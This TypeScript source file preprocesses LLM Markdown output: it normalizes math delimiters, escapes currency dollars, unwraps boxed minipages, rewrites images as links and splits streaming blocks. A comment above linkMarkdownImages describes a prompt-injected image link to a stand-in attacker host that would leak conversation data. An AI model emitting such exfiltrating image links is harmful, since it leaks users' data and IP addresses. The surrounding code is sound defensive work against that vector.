type DisplayMathStyle = NonNullable<MathDelimiterOptions['displayMathStyle']>

const CURRENCY_AMOUNT_STICKY = /-?(?:\d{1,3}(?:,\d{3})+|\d+)(?:\.\d+)?(?:[kKmMbB])?/y
const CURRENCY_DELIM_CHAR = /[\s.,;:!?)}\]/“”‘’'"–—-]/
const CURRENCY_EMPHASIS_STICKY = /[*_~]{1,3}(?=$|[\s.,;:!?)}\]/“”‘’'"–—-])/y

const BOXED_MINIPAGE_OPEN_STICKY = /\\\[\s*\\boxed\{\s*\\begin\{minipage\}\{[^}\n]+\}/y
const BOXED_MINIPAGE_CLOSE_STICKY = /\\end\{minipage\}\s*\}\s*\\\]/y
const BLANK_LINE_PATTERN = /\r?\n[ \t]*\r?\n/
const MULTILINE_DISPLAY_MATH = /^[ \t]*\$\$[ \t]*\r?\n([\s\S]*?)\r?\n[ \t]*\$\$[ \t]*$/gm
const SINGLE_LINE_DISPLAY_MATH = /^[ \t]*\$\$([^\r\n]*?)\$\$[ \t]*$/gm

function normalizeDisplayMath(tex: string, style: DisplayMathStyle): string {
  if (style === 'single-line') return tex.trim().replace(/\s*\r?\n\s*/g, ' ')
  return tex.split(/\r?\n/).map((line) => line.trim()).filter(Boolean).join('\n')
}

function displayMathBlock(tex: string, style: DisplayMathStyle): string {
  const normalized = normalizeDisplayMath(tex, style)
  return style === 'single-line' ? `$$${normalized}$$` : `$$\n${normalized}\n$$`
}

function isEscaped(content: string, index: number): boolean {
  let backslashes = 0
  for (let cursor = index - 1; cursor >= 0 && content.charCodeAt(cursor) === 92 /* '\\' */; cursor -= 1) {
    backslashes += 1
  }
  return (backslashes & 1) === 1
}

/** Replace `\[...\]` pairs by nesting depth, so an inner block cannot close its enclosing one. */
function replaceBracketDisplayMath(content: string, style: DisplayMathStyle): string {
  if (!content.includes('\\[')) return content
  let result = ''
  let cursor = 0
  let opening = -1
  let depth = 0
  for (let index = 0; index < content.length - 1; index += 1) {
    // The increment below consumes both characters of every backslash escape,
    // so this loop never visits an escaped backslash. Looking backwards here
    // would rescan the same prefix for every pair in a long backslash run.
    if (content.charCodeAt(index) !== 92 /* '\\' */) continue
    const delimiter = content.charCodeAt(index + 1)
    if (delimiter === 91 /* '[' */) {
      if (depth === 0) opening = index
      depth += 1
    } else if (delimiter === 93 /* ']' */ && depth > 0) {
      depth -= 1
      if (depth === 0) {
        result += `${content.slice(cursor, opening)}\n${displayMathBlock(content.slice(opening + 2, index), style)}\n`
        cursor = index + 2
      }
    }
    index += 1
  }
  return cursor === 0 ? content : result + content.slice(cursor)
}

function isCurrencyDollar(content: string, index: number): boolean {
  CURRENCY_AMOUNT_STICKY.lastIndex = index + 1
  const amount = CURRENCY_AMOUNT_STICKY.exec(content)
  if (!amount) return false

  const afterIndex = CURRENCY_AMOUNT_STICKY.lastIndex
  if (afterIndex >= content.length) return true
  const next = content[afterIndex]!
  if (next === '$') return false
  if (CURRENCY_DELIM_CHAR.test(next)) return true
  CURRENCY_EMPHASIS_STICKY.lastIndex = afterIndex
  return CURRENCY_EMPHASIS_STICKY.test(content)
}

function closingInlineDollar(content: string, opening: number): number {
  for (let cursor = opening + 1; cursor < content.length; cursor += 1) {
    const code = content.charCodeAt(cursor)
    if (code === 10 || code === 13) return -1
    if (code !== 36 /* '$' */ || isEscaped(content, cursor)) continue
    if (content.charCodeAt(cursor - 1) === 36 || content.charCodeAt(cursor + 1) === 36) continue
    return cursor
  }
  return -1
}

function inlineMath(tex: string, options: MathDelimiterOptions): string {
  // Native inline math is a single text span. Long expressions can be
  // clipped by the viewport with no way to pan across the span.
  return options.maxInlineMathLength !== undefined && tex.length > options.maxInlineMathLength
    ? `\n\n${displayMathBlock(tex, options.displayMathStyle ?? 'single-line')}\n\n`
    : `$${tex}$`
}

function protectLiteralDollars(content: string, options: MathDelimiterOptions): string {
  let pos = content.indexOf('$')
  if (pos === -1) return content
  let result = ''
  let cursor = 0
  const maxInline = options.maxInlineMathLength
  while (pos !== -1) {
    if (isEscaped(content, pos)) {
      pos = content.indexOf('$', pos + 1)
      continue
    }
    if (content.charCodeAt(pos + 1) === 36 /* '$' */) {
      pos = content.indexOf('$', pos + 2)
      continue
    }
    if (!isCurrencyDollar(content, pos)) {
      const closing = closingInlineDollar(content, pos)
      if (closing !== -1) {
        const tex = content.slice(pos + 1, closing)
        if (tex.length > 0 && tex.trim() === tex) {
          if (maxInline !== undefined && tex.length > maxInline) {
            result += content.slice(cursor, pos) + inlineMath(tex, options)
            cursor = closing + 1
          }
          pos = content.indexOf('$', closing + 1)
          continue
        }
      }
    }
    result += `${content.slice(cursor, pos)}\\$`
    cursor = pos + 1
    pos = content.indexOf('$', pos + 1)
  }
  return cursor === 0 ? content : result + content.slice(cursor)
}

function findUnescapedDelimiter(content: string, needle: string, from: number): number {
  let pos = content.indexOf(needle, from)
  while (pos !== -1 && isEscaped(content, pos)) {
    pos = content.indexOf(needle, pos + 1)
  }
  return pos
}

/**
 * Turn `\(...\)` into inline math and escape literal dollars in the text around it.
 * Explicit delimiters are never currency, so `\(1-x\)` must not become an escaped `\$1-x\$`.
 */
function normalizeInlineMath(content: string, options: MathDelimiterOptions): string {
  let open = findUnescapedDelimiter(content, '\\(', 0)
  if (open === -1) return protectLiteralDollars(content, options)
  let result = ''
  let cursor = 0
  while (open !== -1) {
    const close = findUnescapedDelimiter(content, '\\)', open + 2)
    if (close === -1) break
    const raw = content.slice(open + 2, close)
    const tex = raw.trim().replace(/[ \t]*\r?\n[ \t]*/g, ' ')
    if (tex && !BLANK_LINE_PATTERN.test(raw)) {
      result += protectLiteralDollars(content.slice(cursor, open), options) + inlineMath(tex, options)
      cursor = close + 2
    }
    open = findUnescapedDelimiter(content, '\\(', close + 2)
  }
  if (cursor === 0) return protectLiteralDollars(content, options)
  return result + protectLiteralDollars(content.slice(cursor), options)
}

function normalizeMathInProse(part: string, options: MathDelimiterOptions, style: DisplayMathStyle): string {
  if (!part.includes('$') && !part.includes('\\')) return part
  let current = part.includes('\\[') ? replaceBracketDisplayMath(part, style) : part
  if (current.includes('$$')) {
    current = current.replace(MULTILINE_DISPLAY_MATH, (_match, tex: string) => displayMathBlock(tex, style))
  }
  if (current.includes('\\(')) {
    current = normalizeInlineMath(current, options)
  } else if (current.includes('$')) {
    current = protectLiteralDollars(current, options)
  }
  if (style === 'multiline' && current.includes('$$')) {
    current = current.replace(SINGLE_LINE_DISPLAY_MATH, (_match, tex: string) => `$$\n${tex}\n$$`)
  }
  return current
}

// Some models put an entire prose document inside a LaTeX minipage and box it
// as one display equation. Math renderers cannot parse document environments or
// nested display math, so expose the prose and inner equations to Markdown.
function unwrapBoxedMinipagesInProse(part: string): string {
  if (!part.includes('boxed') || !part.includes('\\begin{minipage}') || !part.includes('\\end{minipage}')) {
    return part
  }
  let result = ''
  let cursor = 0
  let search = 0
  const END_NEEDLE = '\\end{minipage}'
  while (search < part.length) {
    const openPos = part.indexOf('\\[', search)
    if (openPos === -1) break
    BOXED_MINIPAGE_OPEN_STICKY.lastIndex = openPos
    if (!BOXED_MINIPAGE_OPEN_STICKY.exec(part)) {
      search = openPos + 2
      continue
    }
    const bodyStart = BOXED_MINIPAGE_OPEN_STICKY.lastIndex
    let endSearch = bodyStart
    let closeEnd = -1
    let bodyEnd = -1
    while (endSearch < part.length) {
      const endPos = part.indexOf(END_NEEDLE, endSearch)
      if (endPos === -1) break
      BOXED_MINIPAGE_CLOSE_STICKY.lastIndex = endPos
      if (BOXED_MINIPAGE_CLOSE_STICKY.exec(part)) {
        bodyEnd = endPos
        closeEnd = BOXED_MINIPAGE_CLOSE_STICKY.lastIndex
        break
      }
      endSearch = endPos + END_NEEDLE.length
    }
    // If no valid closing `\end{minipage} } \]` exists anywhere after bodyStart,
    // no later opener can possibly close either.
    if (closeEnd === -1) break
    const body = part.slice(bodyStart, bodyEnd)
    let item = 0
    const markdown = body.trim()
      .replace(/^([ \t]*)\\textbf\{([^{}]*)\}/gm, '$1**$2**')
      .replace(/^[ \t]*\\begin\{enumerate\}[ \t]*$/gm, '')
      .replace(/^[ \t]*\\end\{enumerate\}[ \t]*$/gm, '')
      .replace(/^[ \t]*\\item[ \t]+/gm, () => `\n\n**${++item}.** `)
      .trim()
    result += `${part.slice(cursor, openPos)}\n\n${markdown}\n\n`
    cursor = closeEnd
    search = closeEnd
  }
  return cursor === 0 ? part : result + part.slice(cursor)
}

function linkImagesInProse(part: string): string {
  let pos = part.indexOf('![')
  if (pos === -1) return part
  let result = ''
  let cursor = 0
  while (pos !== -1) {
    if (!isEscaped(part, pos)) {
      result += part.slice(cursor, pos) + (part.charCodeAt(pos + 2) === 93 /* ']' */ ? '[🖼 Image' : '[🖼 ')
      cursor = pos + 2
    }
    pos = part.indexOf('![', pos + 2)
  }
  return cursor === 0 ? part : result + part.slice(cursor)
}

/** Checks if `pos` is preceded only by 0-3 ASCII spaces since the start of the line. Returns the line start or -1. */
function fenceLineStart(content: string, pos: number): number {
  let spaces = 0
  let cur = pos - 1
  while (cur >= 0 && content.charCodeAt(cur) === 32 /* ' ' */ && spaces < 3) {
    spaces += 1
    cur -= 1
  }
  if (cur < 0 || content.charCodeAt(cur) === 10 /* '\n' */) return cur + 1
  return -1
}

/** Returns true when an indented fence at `lineStart` sits inside a preceding list item container. */
function isInsideListContainer(content: string, lineStart: number, fenceIndent: number): boolean {
  if (fenceIndent <= 0 || lineStart <= 0) return false
  let curEnd = lineStart - 1
  if (curEnd >= 0 && content.charCodeAt(curEnd) === 13) curEnd -= 1
  // Scan preceding lines back to a list marker with indentation strictly less than `fenceIndent`.
  let linesChecked = 0
  while (curEnd >= 0 && linesChecked < 32) {
    linesChecked += 1
    const prevNl = content.lastIndexOf('\n', curEnd)
    const prevStart = prevNl === -1 ? 0 : prevNl + 1
    let p = prevStart
    let spaces = 0
    while (p <= curEnd && content.charCodeAt(p) === 32) {
      spaces += 1
      p += 1
    }
    if (p <= curEnd) {
      if (spaces < fenceIndent) {
        const ch = content.charCodeAt(p)
        // Unordered list marker: `- `, `* `, `+ `
        if ((ch === 45 || ch === 42 || ch === 43) && (p + 1 > curEnd || content.charCodeAt(p + 1) === 32 || content.charCodeAt(p + 1) === 9)) {
          return true
        }
        // Ordered list marker: `1. ` or `1) `
        if (ch >= 48 && ch <= 57) {
          let d = p + 1
          while (d <= curEnd && content.charCodeAt(d) >= 48 && content.charCodeAt(d) <= 57) d += 1
          if (d <= curEnd && (content.charCodeAt(d) === 46 || content.charCodeAt(d) === 41)
            && (d + 1 > curEnd || content.charCodeAt(d + 1) === 32 || content.charCodeAt(d + 1) === 9)) {
            return true
          }
        }
        return false
      }
    }
    curEnd = prevNl - 1
    if (curEnd >= 0 && content.charCodeAt(curEnd) === 13) curEnd -= 1
  }
  return false
}

/** Finds the end offset of a fenced code block starting at `lineStart` with marker char `marker` repeated `count` times. */
function findFencedBlockEnd(content: string, openLineEnd: number, marker: number, count: number, containerIndent = 0): number {
  let pos = openLineEnd
  while (pos < content.length) {
    let lineEnd = content.indexOf('\n', pos)
    const nextPos = lineEnd === -1 ? content.length : lineEnd + 1
    if (lineEnd === -1) lineEnd = content.length
    const trimEnd = lineEnd > pos && content.charCodeAt(lineEnd - 1) === 13 ? lineEnd - 1 : lineEnd

    let cur = pos
    let spaces = 0
    while (cur < trimEnd && content.charCodeAt(cur) === 32) {
      cur += 1
      spaces += 1
    }
    // Non-blank line unindented past an enclosing list container ends the container and any unclosed fence inside it.
    if (containerIndent > 0 && cur < trimEnd && spaces < containerIndent && content.charCodeAt(cur) !== 9) {
      return pos
    }
    if (spaces <= 3) {
      let marks = 0
      while (cur < trimEnd && content.charCodeAt(cur) === marker) {
        cur += 1
        marks += 1
      }
      if (marks >= count) {
        while (cur < trimEnd && (content.charCodeAt(cur) === 32 || content.charCodeAt(cur) === 9)) cur += 1
        if (cur === trimEnd) return lineEnd
      }
    }
    pos = nextPos
  }
  // Open streaming fence: protect all remaining content to EOF.
  return content.length
}

/**
 * Linearly scans Markdown code fences (both closed and open streaming ``` / ~~~ fences)
 * and inline code spans once, invoking `transformProse` only on non-code regions.
 */
function transformMarkdownProse(content: string, transformProse: (prose: string) => string): string {
  const hasTicks = content.includes('`')
  const hasTildes = content.includes('~~~')
  if (!hasTicks && !hasTildes) return transformProse(content)

  let result = ''
  let proseStart = 0
  let scanPos = 0
  let failedTickEnd: Map<number, number> | undefined

  while (scanPos < content.length) {
    const nextTick = hasTicks ? content.indexOf('`', scanPos) : -1
    const nextTilde = hasTildes ? content.indexOf('~~~', scanPos) : -1
    let pos: number
    if (nextTick === -1 && nextTilde === -1) break
    if (nextTick === -1) pos = nextTilde
    else if (nextTilde === -1) pos = nextTick
    else pos = nextTick < nextTilde ? nextTick : nextTilde

    const ch = content.charCodeAt(pos)
    let runEnd = pos + 1
    while (runEnd < content.length && content.charCodeAt(runEnd) === ch) runEnd += 1
    const runLen = runEnd - pos

    if (ch === 126 /* '~' */) {
      const lineStart = fenceLineStart(content, pos)
      if (lineStart !== -1 && runLen >= 3) {
        const nl = content.indexOf('\n', runEnd)
        const openLineEnd = nl === -1 ? content.length : nl + 1
        const fenceIndent = pos - lineStart
        const containerIndent = isInsideListContainer(content, lineStart, fenceIndent) ? fenceIndent : 0
        const fenceEnd = findFencedBlockEnd(content, openLineEnd, 126, runLen, containerIndent)
        if (lineStart > proseStart) result += transformProse(content.slice(proseStart, lineStart))
        result += content.slice(lineStart, fenceEnd)
        proseStart = fenceEnd
        scanPos = fenceEnd
        continue
      }
      scanPos = runEnd
      continue
    }

    // Backtick run: check for line-start fenced code block first.
    if (runLen >= 3) {
      const lineStart = fenceLineStart(content, pos)
      if (lineStart !== -1) {
        const nl = content.indexOf('\n', runEnd)
        const openLineEnd = nl === -1 ? content.length : nl + 1
        const infoEnd = nl === -1 ? content.length : nl
        // CommonMark: backtick fence info strings cannot contain backticks.
        let hasTickInInfo = false
        for (let k = runEnd; k < infoEnd; k += 1) {
          if (content.charCodeAt(k) === 96) { hasTickInInfo = true; break }
        }
        if (!hasTickInInfo) {
          const fenceIndent = pos - lineStart
          const containerIndent = isInsideListContainer(content, lineStart, fenceIndent) ? fenceIndent : 0
          const fenceEnd = findFencedBlockEnd(content, openLineEnd, 96, runLen, containerIndent)
          if (lineStart > proseStart) result += transformProse(content.slice(proseStart, lineStart))
          result += content.slice(lineStart, fenceEnd)
          proseStart = fenceEnd
          scanPos = fenceEnd
          continue
        }
      }
    }

    // Inline code span: match exact `runLen` closing backticks on the same line
    // (guarantees O(N) scanning and never crosses blank lines or block-level interruptions).
    const knownFail = failedTickEnd?.get(runLen)
    if (knownFail !== undefined && pos < knownFail) {
      scanPos = runEnd
      continue
    }
    const lineEnd = content.indexOf('\n', runEnd)
    const limit = lineEnd === -1 ? content.length : lineEnd
    let search = runEnd
    let closeEnd = -1
    while (search < limit) {
      const candidate = content.indexOf('`', search)
      if (candidate === -1 || candidate >= limit) break
      let candEnd = candidate + 1
      while (candEnd < limit && content.charCodeAt(candEnd) === 96) candEnd += 1
      if (candEnd - candidate === runLen) {
        // Non-empty inline code span (preserves `[^`\n]+` semantics for single ticks).
        if (candidate > runEnd) {
          closeEnd = candEnd
          break
        }
      }
      search = candEnd
    }

    if (closeEnd !== -1) {
      if (pos > proseStart) result += transformProse(content.slice(proseStart, pos))
      result += content.slice(pos, closeEnd)
      proseStart = closeEnd
      scanPos = closeEnd
    } else {
      failedTickEnd ??= new Map()
      failedTickEnd.set(runLen, limit)
      scanPos = runEnd
    }
  }

  if (proseStart === 0) return transformProse(content)
  return proseStart < content.length ? result + transformProse(content.slice(proseStart)) : result
}

export interface MathDelimiterOptions {
  displayMathStyle?: 'single-line' | 'multiline'
  /** Render longer inline expressions as scrollable display math. Omit to preserve inline math. */
  maxInlineMathLength?: number
}

export interface PreprocessMarkdownOptions extends MathDelimiterOptions {
  /** Unwrap `\[\boxed{\begin{minipage}...}\]` documents into prose. Defaults to `true`. */
  unwrapBoxedMinipages?: boolean
  /** Rewrite Markdown images into safe clickable links. Defaults to `true`. */
  linkImages?: boolean
  /** Normalize LaTeX math delimiters and escape literal dollar signs. Defaults to `true`. */
  normalizeMath?: boolean
}

/**
 * Single-pass linear Markdown preprocessor. Scans code fences (including open streaming fences)
 * and inline code spans once, applying boxed-minipage unwrapping, image linking, and math
 * normalization to prose regions in order.
 */
export function preprocessMarkdown(content: string, options: PreprocessMarkdownOptions = {}): string {
  const doBoxed = options.unwrapBoxedMinipages !== false
    && content.includes('boxed')
    && content.includes('\\begin{minipage}')
    && content.includes('\\end{minipage}')
  const doImages = options.linkImages !== false && content.includes('![')
  const doMath = options.normalizeMath !== false && (content.includes('$') || content.includes('\\'))

  if (!doBoxed && !doImages && !doMath) return content

  const style: DisplayMathStyle = options.displayMathStyle ?? 'single-line'
  return transformMarkdownProse(content, (prose) => {
    let out = prose
    if (doBoxed) out = unwrapBoxedMinipagesInProse(out)
    if (doImages) out = linkImagesInProse(out)
    if (doMath) out = normalizeMathInProse(out, options, style)
    return out
  })
}

/** Normalize common LLM math delimiters while preserving ordinary currency and literal dollar signs. */
export function normalizeMathDelimiters(content: string, options: MathDelimiterOptions = {}): string {
  if (!content.includes('$') && !content.includes('\\')) return content
  const style: DisplayMathStyle = options.displayMathStyle ?? 'single-line'
  return transformMarkdownProse(content, (prose) => normalizeMathInProse(prose, options, style))
}

/** Unwrap `\[\boxed{\begin{minipage}...}\]` documents into Markdown prose with their equations intact. */
export function unwrapBoxedMinipages(content: string): string {
  // Search for the distinctive word: a leading-backslash needle repeatedly
  // matches the first character of long escape runs in some string engines.
  if (!content.includes('boxed') || !content.includes('\\begin{minipage}') || !content.includes('\\end{minipage}')) {
    return content
  }
  return transformMarkdownProse(content, unwrapBoxedMinipagesInProse)
}

/**
 * Turn Markdown images into links. Renderers fetch images without a click, so a prompt-injected
 * `![](https://attacker/?d=...)` would leak conversation data and the reader's IP address.
 */
export function linkMarkdownImages(content: string): string {
  if (!content.includes('![')) return content
  return transformMarkdownProse(content, linkImagesInProse)
}

export interface MarkdownBlockSplit {
  /** Completed top-level blocks that will not change as more tokens stream in. */
  stableBlocks: string[]
  /** Trailing active block (empty when content ends on definitions or is blank). */
  tail: string
  /** Reference link definitions (`[label]: url`) and footnote definitions (`[^id]: ...`). */
  definitions: string
}

const LIST_ITEM_START = /^ {0,3}(?:[-+*]|\d{1,9}[.)])(?:[ \t]|$)/
const BLOCKQUOTE_START = /^ {0,3}>/
const LINK_REF_DEF_START = /^ {0,3}\[(?!\^)(?:\\.|[^\]\\])+\]:[ \t]*(?:\S|$)/
const LINK_REF_TITLE_LINE = /^ {0,3}(?:"(?:\\.|[^"\\])*"|'(?:\\.|[^'\\])*'|\((?:\\.|[^()\\])*\))[ \t]*$/
const FOOTNOTE_DEF_START = /^ {0,3}\[\^[^\]\s]+\]:/

function countLeadingSpaces(line: string): number {
  let spaces = 0
  for (let i = 0; i < line.length; i += 1) {
    const ch = line.charCodeAt(i)
    if (ch === 32) spaces += 1
    else if (ch === 9) spaces += 4
    else break
  }
  return spaces
}

function isBlankLine(line: string): boolean {
  for (let i = 0; i < line.length; i += 1) {
    const ch = line.charCodeAt(i)
    if (ch !== 32 && ch !== 9 && ch !== 13) return false
  }
  return true
}

/** Detects a fenced code block opener (` ``` ` or `~~~`). `maxIndent` is 3 at top level, or Infinity inside lists. */
function matchFenceOpen(line: string, maxIndent: number): { marker: number; count: number } | null {
  let i = 0
  let indent = 0
  while (i < line.length && (line.charCodeAt(i) === 32 || line.charCodeAt(i) === 9)) {
    indent += line.charCodeAt(i) === 9 ? 4 : 1
    i += 1
  }
  if (indent > maxIndent || i >= line.length) return null
  const ch = line.charCodeAt(i)
  if (ch !== 96 /* '`' */ && ch !== 126 /* '~' */) return null
  let count = 0
  while (i < line.length && line.charCodeAt(i) === ch) {
    count += 1
    i += 1
  }
  if (count < 3) return null
  if (ch === 96) {
    // CommonMark: backtick fence info strings cannot contain backticks.
    for (let k = i; k < line.length; k += 1) {
      if (line.charCodeAt(k) === 96) return null
    }
  }
  return { marker: ch, count }
}

function matchFenceClose(line: string, marker: number, minCount: number, maxIndent: number): boolean {
  let i = 0
  let indent = 0
  while (i < line.length && (line.charCodeAt(i) === 32 || line.charCodeAt(i) === 9)) {
    indent += line.charCodeAt(i) === 9 ? 4 : 1
    i += 1
  }
  if (indent > maxIndent || i >= line.length) return false
  let count = 0
  while (i < line.length && line.charCodeAt(i) === marker) {
    count += 1
    i += 1
  }
  if (count < minCount) return false
  while (i < line.length) {
    const ch = line.charCodeAt(i)
    if (ch !== 32 && ch !== 9 && ch !== 13) return false
    i += 1
  }
  return true
}

/** Updates `\[` / `\]` nesting depth for a single line outside code fences, skipping inline code spans. */
function updateBracketMathDepth(line: string, depth: number): number {
  if (!line.includes('\\[') && !line.includes('\\]')) return depth
  let i = 0
  while (i < line.length) {
    const ch = line.charCodeAt(i)
    if (ch === 96 /* '`' */) {
      let ticks = 1
      while (i + ticks < line.length && line.charCodeAt(i + ticks) === 96) ticks += 1
      // Try to skip matching inline code span on this line.
      let j = i + ticks
      let closed = false
      while (j < line.length) {
        if (line.charCodeAt(j) === 96) {
          let closeTicks = 1
          while (j + closeTicks < line.length && line.charCodeAt(j + closeTicks) === 96) closeTicks += 1
          if (closeTicks === ticks) {
            i = j + closeTicks
            closed = true
            break
          }
          j += closeTicks
        } else {
          j += 1
        }
      }
      if (!closed) i += ticks
      continue
    }
    if (ch === 92 /* '\\' */ && i + 1 < line.length) {
      const next = line.charCodeAt(i + 1)
      if (next === 91 /* '[' */) depth += 1
      else if (next === 93 /* ']' */ && depth > 0) depth -= 1
      i += 2
      continue
    }
    i += 1
  }
  return depth
}

/** Updates `$$` display math block state for a single line outside code fences. */
function updateDollarMathState(line: string, inDollarMath: boolean): boolean {
  if (!line.includes('$$')) return inDollarMath
  const trimmed = line.trim()
  if (!inDollarMath) {
    if (!trimmed.startsWith('$$')) return false
    // `$$expr$$` opens and closes on the same line.
    if (trimmed.length >= 4 && trimmed.endsWith('$$')) return false
    return true
  }
  return !trimmed.endsWith('$$')
}

type BlockKind = 'normal' | 'list' | 'blockquote' | 'indented' | 'footnote_def' | 'link_def'

function classifyBlockStart(line: string): BlockKind {
  if (FOOTNOTE_DEF_START.test(line)) return 'footnote_def'
  if (LINK_REF_DEF_START.test(line)) return 'link_def'
  if (BLOCKQUOTE_START.test(line)) return 'blockquote'
  if (LIST_ITEM_START.test(line)) return 'list'
  if (countLeadingSpaces(line) >= 4) return 'indented'
  return 'normal'
}

/** Whether `nextLine` (the first non-blank line after one or more blank lines) continues the current block. */
function continuesBlockAfterBlank(kind: BlockKind, nextLine: string): boolean {
  switch (kind) {
    case 'list':
      return LIST_ITEM_START.test(nextLine) || countLeadingSpaces(nextLine) >= 2
    case 'blockquote':
      return BLOCKQUOTE_START.test(nextLine)
    case 'indented':
      return countLeadingSpaces(nextLine) >= 4
    case 'footnote_def':
      return countLeadingSpaces(nextLine) >= 2
    default:
      return false
  }
}

/**
 * Splits a block starting with `[label]: ...` into leading reference link definitions
 * and any trailing non-definition prose (if a paragraph followed without a blank line).
 */
function partitionLinkDefBlock(block: string): { defs: string; rest: string } {
  const lines = block.split('\n')
  let i = 0
  while (i < lines.length) {
    const line = lines[i]!
    if (!LINK_REF_DEF_START.test(line)) break
    // Check if destination was on the same line or needs the next line.
    const colon = line.indexOf(']:')
    const afterColon = line.slice(colon + 2).trim()
    i += 1
    if (!afterColon && i < lines.length && !isBlankLine(lines[i]!) && !LINK_REF_DEF_START.test(lines[i]!)) {
      // Destination line
      i += 1
    }
    if (i < lines.length && LINK_REF_TITLE_LINE.test(lines[i]!)) {
      // Optional title on following line
      i += 1
    }
  }
  if (i === 0) return { defs: '', rest: block }
  if (i === lines.length) return { defs: block, rest: '' }
  return {
    defs: lines.slice(0, i).join('\n'),
    rest: lines.slice(i).join('\n'),
  }
}

/**
 * Splits streaming or complete Markdown into completed top-level blocks (`stableBlocks`),
 * the trailing active block (`tail`), and collected reference/footnote definitions (`definitions`).
 * Never splits inside fenced code blocks (` ``` ` / `~~~`, including open streaming fences),
 * `$$` / `\[...\]` display math, GFM tables, loose lists, or blockquotes.
 */
export function splitMarkdownBlocks(content: string): MarkdownBlockSplit {
  if (!content) return { stableBlocks: [], tail: '', definitions: '' }

  // Index line boundaries once without copying the whole string into intermediate buffers.
  const lineStarts: number[] = []
  const lineEnds: number[] = []
  let pos = 0
  while (pos <= content.length) {
    const nl = content.indexOf('\n', pos)
    if (nl === -1) {
      lineStarts.push(pos)
      lineEnds.push(content.length)
      break
    }
    lineStarts.push(pos)
    lineEnds.push(nl)
    pos = nl + 1
  }

  const lineCount = lineStarts.length
  const getLine = (index: number): string => {
    const start = lineStarts[index]!
    let end = lineEnds[index]!
    if (end > start && content.charCodeAt(end - 1) === 13) end -= 1
    return content.slice(start, end)
  }

  const contentBlocks: string[] = []
  const definitions: string[] = []
  let endsWithDefinition = false

  let blockStartLine = -1
  let blockLastContentLine = -1
  let blockKind: BlockKind = 'normal'
  let openFence: { marker: number; count: number; maxIndent: number } | null = null
  let inDollarMath = false
  let bracketMathDepth = 0

  const flushBlock = (fromLine: number, toLine: number, kind: BlockKind, isFinal: boolean) => {
    const raw = content.slice(lineStarts[fromLine]!, lineEnds[toLine]!)
    if (!raw.trim()) return
    if (kind === 'footnote_def') {
      definitions.push(raw)
      if (isFinal) endsWithDefinition = true
      return
    }
    if (kind === 'link_def') {
      const { defs, rest } = partitionLinkDefBlock(raw)
      if (defs) definitions.push(defs)
      if (rest.trim()) {
        contentBlocks.push(rest)
        if (isFinal) endsWithDefinition = false
      } else if (isFinal) {
        endsWithDefinition = true
      }
      return
    }
    contentBlocks.push(raw)
    if (isFinal) endsWithDefinition = false
  }

  let i = 0
  while (i < lineCount) {
    const line = getLine(i)
    const blank = isBlankLine(line)

    if (blockStartLine === -1) {
      if (blank) {
        i += 1
        continue
      }
      blockStartLine = i
      blockLastContentLine = i
      blockKind = classifyBlockStart(line)
      const fence = matchFenceOpen(line, 3)
      if (fence) {
        openFence = { ...fence, maxIndent: 3 }
      } else {
        inDollarMath = updateDollarMathState(line, false)
        bracketMathDepth = updateBracketMathDepth(line, 0)
      }
      i += 1
      continue
    }

    if (openFence) {
      if (matchFenceClose(line, openFence.marker, openFence.count, openFence.maxIndent)) {
        openFence = null
      }
      if (!blank) blockLastContentLine = i
      i += 1
      continue
    }

    if (inDollarMath) {
      inDollarMath = updateDollarMathState(line, true)
      if (!blank) blockLastContentLine = i
      i += 1
      continue
    }

    if (bracketMathDepth > 0) {
      bracketMathDepth = updateBracketMathDepth(line, bracketMathDepth)
      if (!blank) blockLastContentLine = i
      i += 1
      continue
    }

    if (blank) {
      // Look ahead past consecutive blank lines to see if a new block starts or this one continues.
      let next = i + 1
      while (next < lineCount && isBlankLine(getLine(next))) next += 1
      if (next >= lineCount) {
        // Trailing blank lines before EOF: keep current block as the trailing block (streaming-safe).
        break
      }
      const nextLine = getLine(next)
      if (continuesBlockAfterBlank(blockKind, nextLine)) {
        i = next
        continue
      }
      // A non-continuing block follows after blank line(s), so the current block is complete.
      flushBlock(blockStartLine, blockLastContentLine, blockKind, false)
      blockStartLine = -1
      blockLastContentLine = -1
      blockKind = 'normal'
      i = next
      continue
    }

    // Non-blank line inside current block.
    const maxFenceIndent = blockKind === 'list' || blockKind === 'footnote_def' ? Infinity : 3
    const fence = matchFenceOpen(line, maxFenceIndent)
    if (fence) {
      openFence = { ...fence, maxIndent: maxFenceIndent }
    } else {
      inDollarMath = updateDollarMathState(line, false)
      bracketMathDepth = updateBracketMathDepth(line, 0)
    }
    blockLastContentLine = i
    i += 1
  }

  if (blockStartLine !== -1) {
    // If an open fence or math block is still unclosed at EOF, preserve trailing blank lines inside it.
    const endLine = openFence || inDollarMath || bracketMathDepth > 0 ? lineCount - 1 : blockLastContentLine
    flushBlock(blockStartLine, endLine, blockKind, true)
  }

  const definitionsText = definitions.join('\n\n')
  if (contentBlocks.length === 0) {
    return { stableBlocks: [], tail: '', definitions: definitionsText }
  }
  if (endsWithDefinition) {
    return { stableBlocks: contentBlocks, tail: '', definitions: definitionsText }
  }
  const tail = contentBlocks.pop()!
  return { stableBlocks: contentBlocks, tail, definitions: definitionsText }
}
